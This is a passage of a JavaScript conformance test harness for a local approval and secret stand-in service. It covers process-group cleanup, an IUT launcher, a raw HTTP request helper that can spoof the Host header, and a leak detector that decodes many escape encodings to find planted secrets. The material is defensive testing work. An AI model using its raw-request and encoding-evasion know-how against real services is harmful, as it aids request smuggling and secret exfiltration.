  async start() { await new Promise(r => this.server.listen(0, '127.0.0.1', r)); this.url = `http://127.0.0.1:${this.server.address().port}/approve`; return this }
  stop() { this.server.closeAllConnections?.(); this.server.close() }
  async #handle(q, s) {
    const chunks = []
    for await (const c of q) chunks.push(c)
    let card = null
    try { card = JSON.parse(Buffer.concat(chunks).toString('utf8')) } catch { /* kept as null */ }
    this.cards.push(card)
    const a = await this.answer(card)
    s.writeHead(a.status ?? 200, { 'content-type': 'application/json' })
    s.end(a.raw ?? JSON.stringify(a.body ?? {}))
  }
}

// The card digest, computed here independently of the IUT (section 8).
export const digestOf = c => sha(JSON.stringify([c.name, c.consumer, c.method, c.origin, c.path, c.body_sha256]))

// Every IUT the harness starts leads its own process group, and the group is stopped on every way out: a case that
// fails between starting an instance and stopping it, an IUT that never says it is listening, a suite ended by a
// thrown error or a signal, an IUT that ignores SIGTERM, and whatever the IUT started itself (a wrapper's gate). A
// stop sends SIGTERM to the group and SIGKILL 2 s later; when the suite exits, every group still there gets SIGTERM,
// up to a second to go, then SIGKILL.
// Windows has no negative-PID process groups. taskkill targets this child's tree, including wrappers.
const windowsChildren = new Map()
const windowsClosing = new Set()
function stopWindows(child) {
  const closed = windowsChildren.get(child)
  if (!closed || windowsClosing.has(closed)) return
  windowsClosing.add(closed)
  if (child.exitCode !== null || child.signalCode !== null) return
  const taskkill = join(process.env.SystemRoot, 'System32', 'taskkill.exe')
  const result = spawnSync(taskkill, ['/PID', String(child.pid), '/T', '/F'], { stdio: 'ignore', windowsHide: true, timeout: 5000 })
  if (result.status !== 0 && child.exitCode === null) {
    try { process.kill(child.pid, 0) } catch (err) { if (err.code === 'ESRCH') return; throw err }
    child.kill()
    throw new Error('could not stop the tracked Windows process tree with taskkill')
  }
}
const groups = new Set()
const gone = pid => { try { process.kill(-pid, 0); return false } catch { return true } }
const signal = (pid, s) => { try { process.kill(-pid, s) } catch { /* already gone */ } }
export function track(child) {
  if (process.platform === 'win32') {
    if (!child.pid) return () => {}
    const closed = new Promise(resolve => child.once('close', resolve))
    windowsChildren.set(child, closed)
    closed.then(() => { windowsChildren.delete(child); windowsClosing.delete(closed) })
    return () => stopWindows(child)
  }
  groups.add(child.pid)
  return () => {
    signal(child.pid, 'SIGTERM')
    setTimeout(() => { signal(child.pid, 'SIGKILL'); groups.delete(child.pid) }, 2000).unref()
  }
}
process.on('exit', () => {
  for (const child of windowsChildren.keys()) stopWindows(child)
  const left = [...groups].filter(p => !gone(p))
  for (const p of left) signal(p, 'SIGTERM')
  // The event loop is over, so wait by blocking; a leader that exited but was not reaped still counts as there.
  const tick = new Int32Array(new SharedArrayBuffer(4)), until = Date.now() + 1000
  while (left.some(p => !gone(p)) && Date.now() < until) Atomics.wait(tick, 0, 0, 20)
  for (const p of left) signal(p, 'SIGKILL')
})
// A signal ends the suite through `exit`, so the handler above runs (by default Node would skip it).
for (const s of ['SIGINT', 'SIGTERM', 'SIGHUP']) process.on(s, () => process.exit(128 + os.signals[s]))

// Launch the IUT. `command` is an argv array in which "{config}" is replaced by the config path. Its output goes to
// a 0600 file that the leak check reads too; the IUT may log, but never a value.
export async function launch(command, config, work) {
  const path = join(work, `config-${randomBytes(4).toString('hex')}.json`)
  writeFileSync(path, typeof config === 'string' ? config : JSON.stringify(config), { mode: 0o600 })
  const logPath = path.replace(/\.json$/, '.log')
  const child = spawn(command[0], command.slice(1).map(a => a.replaceAll('{config}', path)), { stdio: ['ignore', 'pipe', 'pipe'], env: { ...process.env, TZ: 'UTC' }, detached: process.platform !== 'win32', windowsHide: true })
  const kill = track(child)
  let log = ''
  const done = new Promise((resolve, reject) => {
    // What a program that does not start says is kept like the rest, for the leak check and for a case to read.
    const failed = why => { writeFileSync(logPath, log, { mode: 0o600 }); reject(Object.assign(new Error(why), { log })) }
    const t = setTimeout(() => { kill(); failed('the IUT did not print "listening URL" within 15 s') }, 15000)
    child.stdout.on('data', d => { log += d; const m = log.match(/listening (http:\/\/127\.0\.0\.1:\d+)/); if (m) { clearTimeout(t); resolve(m[1]) } })
    child.stderr.on('data', d => { log += d })
    child.on('close', code => { clearTimeout(t); failed(`the IUT exited with ${code}`) })
  })
  const url = await done
  return { url, stop: () => { kill(); writeFileSync(logPath, log, { mode: 0o600 }) }, child }
}

// A request with exactly the bytes given, for request targets fetch would clean up. Returns the status, or 0 if the
// IUT closed the connection.
// `host`: another Host than the address connected to; null sends none.
export function raw(base, requestLine, headers = [], body = '', host = new URL(base).host) {
  const { hostname, port } = new URL(base)
  return new Promise(resolve => {
    const sock = connect(Number(port), hostname)
    let data = Buffer.alloc(0), late = false
    sock.on('data', d => { data = Buffer.concat([data, d]) })
    sock.on('error', () => {})   // `close` follows, with what came before a reset
    sock.on('close', () => { const t = data.toString('latin1'); resolve({ status: Number(t.match(/^HTTP\/1\.[01] (\d{3})/)?.[1] ?? 0), refusal: t.match(/\r\nsti-refusal: *([a-z-]+)/i)?.[1], text: t, late }) })
    sock.write(Buffer.concat([Buffer.from(requestLine, 'utf8'), Buffer.from(`\r\n${host === null ? '' : `Host: ${host}\r\n`}${headers.map(h => h + '\r\n').join('')}${body ? `Content-Length: ${Buffer.byteLength(body)}\r\n` : ''}Connection: close\r\n\r\n${body}`)]))
    setTimeout(() => { late = true; sock.destroy() }, 5000)
  })
}

// Every form of every planted value, and whether any of them, or a raw value in the decoded view, is in `text`.
// Besides the reference's own decoded view, the judge has one of its own that shares no code with it: numeric
// entities of any length, \u, \x and percent escapes, NULs, undone three times over. An encoding the reference
// misses is then not missed by the judge too.
export function leaks(text, values) {
  const t = String(text), view = decodedView(t)
  const mine = judgeViews(t)
  // Also in lowercase: header names arrive lowercased, and a lowercased value is most of it (all of a hex one).
  const low = mine.toLowerCase()
  return values.some(v => formsOf(v).some(f => t.includes(f)) || view.includes(v) || mine.includes(v) || low.includes(v.toLowerCase()))
}
const known = new Map()
const formsOf = v => { let f = known.get(v); if (!f) known.set(v, f = forms(v)); return f }
// The body of a raw response, chunked or not, as far as it got: a cut stream keeps what arrived before the cut.
export function rawBody(text) {
  const end = text.indexOf('\r\n\r\n')
  if (end < 0) return ''
  let rest = text.slice(end + 4)
  if (!/\r\ntransfer-encoding: *chunked/i.test(text.slice(0, end))) return rest
  let out = ''
  for (;;) {
    const nl = rest.indexOf('\r\n'), n = parseInt(rest.slice(0, nl), 16)
    if (nl < 0 || !(n > 0)) return out
    out += rest.slice(nl + 2, nl + 2 + n)
    rest = rest.slice(nl + 4 + n)
  }
}

// The longest run of `v` the judge reads in `text`: a cut stream may have let part of a value out.
export function longestRun(text, v) {
  const t = judgeViews(String(text))
  let best = 0
  for (let j = 0; j < v.length; j++) while (j + best < v.length && t.includes(v.slice(j, j + best + 1))) best++
  return best
}
// Every HTML named reference that stands for one ASCII character (WHATWG's list), in the judge's own table.
const JUDGE_NAMED = { Tab: '\t', NewLine: '\n', excl: '!', quot: '"', QUOT: '"', num: '#', dollar: '$', percnt: '%', amp: '&', AMP: '&', apos: "'", lpar: '(', rpar: ')', ast: '*', midast: '*', plus: '+', comma: ',', period: '.', sol: '/', colon: ':', semi: ';', lt: '<', LT: '<', equals: '=', gt: '>', GT: '>', quest: '?', commat: '@', lsqb: '[', lbrack: '[', bsol: '\\', rsqb: ']', rbrack: ']', Hat: '^', lowbar: '_', UnderBar: '_', grave: '`', DiacriticalGrave: '`', lcub: '{', lbrace: '{', verbar: '|', vert: '|', VerticalLine: '|', rcub: '}', rbrace: '}' }
// Every text on the way counts, not only the last: `&#x` right before a value of hex digits reads on into it, so a value
// that is whole after one step is gone after the next (16.15).
function judgeViews(t) {
  const ch = n => (n > 0 && n < 0x110000 ? String.fromCodePoint(n) : '')
  const nuls = t => t.replaceAll('\0', '')
  const steps = [nuls, t => t.replace(/&#[xX]([0-9a-fA-F]+);?/g, (_, h) => ch(parseInt(h, 16))), t => t.replace(/&#([0-9]+);?/g, (_, d) => ch(parseInt(d, 10))),
    t => t.replace(/&([A-Za-z]+);/g, (m, n) => JUDGE_NAMED[n] ?? JUDGE_NAMED[n.toLowerCase()] ?? m),
    t => t.replace(/\\u([0-9a-fA-F]{4})/g, (_, h) => ch(parseInt(h, 16))), t => t.replace(/\\x([0-9a-fA-F]{2})/g, (_, h) => ch(parseInt(h, 16))), t => t.replace(/\\(.)/g, '$1'),
    t => t.replace(/%([0-9a-fA-F]{2})/g, (_, h) => String.fromCharCode(parseInt(h, 16)))]
  const views = [t = nuls(t)]
  for (let i = 0; i < 3; i++) for (const step of steps) { const u = step(t); if (u !== t) views.push(t = u) }
  return views.join('\n\n')
}

export function scratch() {
  // The real path: on macOS the temporary folder is behind the /var symlink, and the run binding takes real paths only.
  const d = realpathSync(mkdtempSync(join(tmpdir(), 'standin-conform-')))
  const remove = () => rmSync(d, { recursive: true, force: true })
  return {
    dir: d,
    files: () => readdirSync(d).map(f => join(d, f)).filter(f => statSync(f).isFile()),
    // A Windows process may still have its receipt file open while termination completes.
    remove: () => windowsClosing.size ? Promise.all([...windowsClosing]).then(remove) : remove(),
    read: f => readFileSync(f),
  }
}
